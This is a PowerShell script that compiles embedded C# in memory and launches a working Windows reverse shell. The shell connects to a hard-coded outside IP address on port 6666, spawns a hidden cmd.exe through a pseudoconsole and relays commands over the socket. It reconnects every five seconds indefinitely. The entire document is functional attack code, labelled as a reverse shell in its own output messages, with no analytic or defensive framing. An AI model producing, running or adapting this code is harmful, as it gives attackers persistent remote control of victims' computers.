$testCode = @"
using System;
using System.Net.Sockets;
using System.IO;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Threading;
using System.Text;

namespace Rev
{
    public class Program
    {
        // WinAPI constants
        private const uint PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE = 0x00020016;
        private const uint EXTENDED_STARTUPINFO_PRESENT = 0x00080000;
        private const uint CREATE_UNICODE_ENVIRONMENT = 0x00000400;
        private const uint CREATE_NO_WINDOW = 0x08000000;

        [StructLayout(LayoutKind.Sequential)]
        private struct COORD
        {
            public short X;
            public short Y;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct STARTUPINFOEX
        {
            public STARTUPINFO StartupInfo;
            public IntPtr lpAttributeList;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct STARTUPINFO
        {
            public int cb;
            public string lpReserved;
            public string lpDesktop;
            public string lpTitle;
            public int dwX;
            public int dwY;
            public int dwXSize;
            public int dwYSize;
            public int dwXCountChars;
            public int dwYCountChars;
            public int dwFillAttribute;
            public int dwFlags;
            public short wShowWindow;
            public short cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput;
            public IntPtr hStdOutput;
            public IntPtr hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct SECURITY_ATTRIBUTES
        {
            public int nLength;
            public IntPtr lpSecurityDescriptor;
            public int bInheritHandle;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct PROCESS_INFORMATION
        {
            public IntPtr hProcess;
            public IntPtr hThread;
            public int dwProcessId;
            public int dwThreadId;
        }

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CreatePipe(out IntPtr hReadPipe, out IntPtr hWritePipe,
            ref SECURITY_ATTRIBUTES lpPipeAttributes, int nSize);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CloseHandle(IntPtr hObject);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern int CreatePseudoConsole(COORD size, IntPtr hInput, IntPtr hOutput, uint dwFlags, out IntPtr phConsole);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern int ClosePseudoConsole(IntPtr hpc);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool InitializeProcThreadAttributeList(IntPtr lpAttributeList, int dwAttributeCount, int dwFlags, ref IntPtr lpSize);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool UpdateProcThreadAttribute(IntPtr lpAttributeList, uint dwFlags, IntPtr attribute, IntPtr lpValue, IntPtr cbSize, IntPtr lpPreviousValue, IntPtr lpReturnSize);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CreateProcess(
            string lpApplicationName,
            string lpCommandLine,
            ref SECURITY_ATTRIBUTES lpProcessAttributes,
            ref SECURITY_ATTRIBUTES lpThreadAttributes,
            bool bInheritHandles,
            uint dwCreationFlags,
            IntPtr lpEnvironment,
            string lpCurrentDirectory,
            ref STARTUPINFOEX lpStartupInfo,
            ref PROCESS_INFORMATION lpProcessInformation);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool ReadFile(IntPtr hFile, byte[] lpBuffer, uint nNumberOfBytesToRead, out uint lpNumberOfBytesRead, IntPtr lpOverlapped);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool WriteFile(IntPtr hFile, byte[] lpBuffer, uint nNumberOfBytesToWrite, out uint lpNumberOfBytesWritten, IntPtr lpOverlapped);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern uint WaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);

        private const uint INFINITE = 0xFFFFFFFF;

        public static void Main()
        {
            string host = "82.115.7.144";
            int port = 6666;

            while (true)
            {
                try
                {
                    using (TcpClient client = new TcpClient(host, port))
                    using (NetworkStream stream = client.GetStream())
                    {
                        // Send initial message
                        byte[] msg = Encoding.ASCII.GetBytes("Connected to remote shell.\r\n");
                        stream.Write(msg, 0, msg.Length);

                        SECURITY_ATTRIBUTES sa = new SECURITY_ATTRIBUTES();
                        sa.nLength = Marshal.SizeOf(typeof(SECURITY_ATTRIBUTES));
                        sa.bInheritHandle = 1;

                        IntPtr hConsoleOutputRead, hConsoleOutputWrite;
                        if (!CreatePipe(out hConsoleOutputRead, out hConsoleOutputWrite, ref sa, 0))
                            continue;

                        IntPtr hConsoleInputRead, hConsoleInputWrite;
                        if (!CreatePipe(out hConsoleInputRead, out hConsoleInputWrite, ref sa, 0))
                        {
                            CloseHandle(hConsoleOutputRead);
                            CloseHandle(hConsoleOutputWrite);
                            continue;
                        }

                        COORD size = new COORD { X = 120, Y = 30 };
                        IntPtr hPC;
                        int hr = CreatePseudoConsole(size, hConsoleInputRead, hConsoleOutputWrite, 0, out hPC);
                        if (hr != 0)
                        {
                            CloseHandle(hConsoleOutputRead);
                            CloseHandle(hConsoleOutputWrite);
                            CloseHandle(hConsoleInputRead);
                            CloseHandle(hConsoleInputWrite);
                            continue;
                        }

                        try
                        {
                            STARTUPINFOEX siEx = new STARTUPINFOEX();
                            siEx.StartupInfo.cb = Marshal.SizeOf(typeof(STARTUPINFOEX));

                            IntPtr lpSize = IntPtr.Zero;
                            InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref lpSize);
                            siEx.lpAttributeList = Marshal.AllocHGlobal(lpSize);

                            if (!InitializeProcThreadAttributeList(siEx.lpAttributeList, 1, 0, ref lpSize))
                            {
                                Marshal.FreeHGlobal(siEx.lpAttributeList);
                                continue;
                            }

                            IntPtr attrValue = hPC;
                            if (!UpdateProcThreadAttribute(siEx.lpAttributeList, 0,
                                (IntPtr)PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE,
                                attrValue, (IntPtr)IntPtr.Size, IntPtr.Zero, IntPtr.Zero))
                            {
                                Marshal.FreeHGlobal(siEx.lpAttributeList);
                                continue;
                            }

                            PROCESS_INFORMATION pi = new PROCESS_INFORMATION();
                            SECURITY_ATTRIBUTES psa = new SECURITY_ATTRIBUTES();
                            psa.nLength = Marshal.SizeOf(typeof(SECURITY_ATTRIBUTES));
                            SECURITY_ATTRIBUTES tsa = new SECURITY_ATTRIBUTES();
                            tsa.nLength = Marshal.SizeOf(typeof(SECURITY_ATTRIBUTES));

                            bool success = CreateProcess(
                                null,
                                "cmd.exe",
                                ref psa,
                                ref tsa,
                                true,
                                EXTENDED_STARTUPINFO_PRESENT | CREATE_UNICODE_ENVIRONMENT | CREATE_NO_WINDOW,
                                IntPtr.Zero,
                                null,
                                ref siEx,
                                ref pi);

                            Marshal.FreeHGlobal(siEx.lpAttributeList);

                            if (!success)
                            {
                                CloseHandle(hPC);
                                CloseHandle(hConsoleOutputRead);
                                CloseHandle(hConsoleOutputWrite);
                                CloseHandle(hConsoleInputRead);
                                CloseHandle(hConsoleInputWrite);
                                continue;
                            }

                            CloseHandle(hConsoleOutputWrite);
                            CloseHandle(hConsoleInputRead);

                            Thread outputThread = new Thread(() =>
                            {
                                byte[] buffer = new byte[8192];
                                while (true)
                                {
                                    uint bytesRead;
                                    if (!ReadFile(hConsoleOutputRead, buffer, (uint)buffer.Length, out bytesRead, IntPtr.Zero) || bytesRead == 0)
                                        break;
                                    stream.Write(buffer, 0, (int)bytesRead);
                                    stream.Flush();
                                }
                            });

                            Thread inputThread = new Thread(() =>
                            {
                                byte[] buffer = new byte[8192];
                                while (true)
                                {
                                    try
                                    {
                                        int bytesRead = stream.Read(buffer, 0, buffer.Length);
                                        if (bytesRead == 0)
                                            break;
                                        uint bytesWritten;
                                        WriteFile(hConsoleInputWrite, buffer, (uint)bytesRead, out bytesWritten, IntPtr.Zero);
                                    }
                                    catch
                                    {
                                        break;
                                    }
                                }
                            });

                            outputThread.Start();
                            inputThread.Start();

                            // Send initial command to get prompt
                            byte[] initCmd = Encoding.ASCII.GetBytes("echo Welcome\r\n");
                            uint written;
                            WriteFile(hConsoleInputWrite, initCmd, (uint)initCmd.Length, out written, IntPtr.Zero);

                            WaitForSingleObject(pi.hProcess, INFINITE);

                            outputThread.Join();
                            inputThread.Join();

                            CloseHandle(pi.hProcess);
                            CloseHandle(pi.hThread);
                            ClosePseudoConsole(hPC);
                            CloseHandle(hConsoleOutputRead);
                            CloseHandle(hConsoleInputWrite);
                        }
                        finally
                        {
                            ClosePseudoConsole(hPC);
                            CloseHandle(hConsoleOutputRead);
                            CloseHandle(hConsoleOutputWrite);
                            CloseHandle(hConsoleInputRead);
                            CloseHandle(hConsoleInputWrite);
                        }
                    }
                }
                catch 
                {
                    Thread.Sleep(5000);
                }
            }
        }
    }
}
"@

try {
    Add-Type -TypeDefinition $testCode -Language CSharp
    Write-Host "Compilation successful!" -ForegroundColor Green
    Write-Host "Starting reverse shell..." -ForegroundColor Yellow
    [Rev.Program]::Main()
}
catch {
    Write-Host "Compilation failed:" -ForegroundColor Red
    Write-Host $_.Exception.Message
    
    if ($_.Exception.InnerException) {
        Write-Host "`nCompiler errors:" -ForegroundColor Red
        Write-Host $_.Exception.InnerException.Message
    }
}
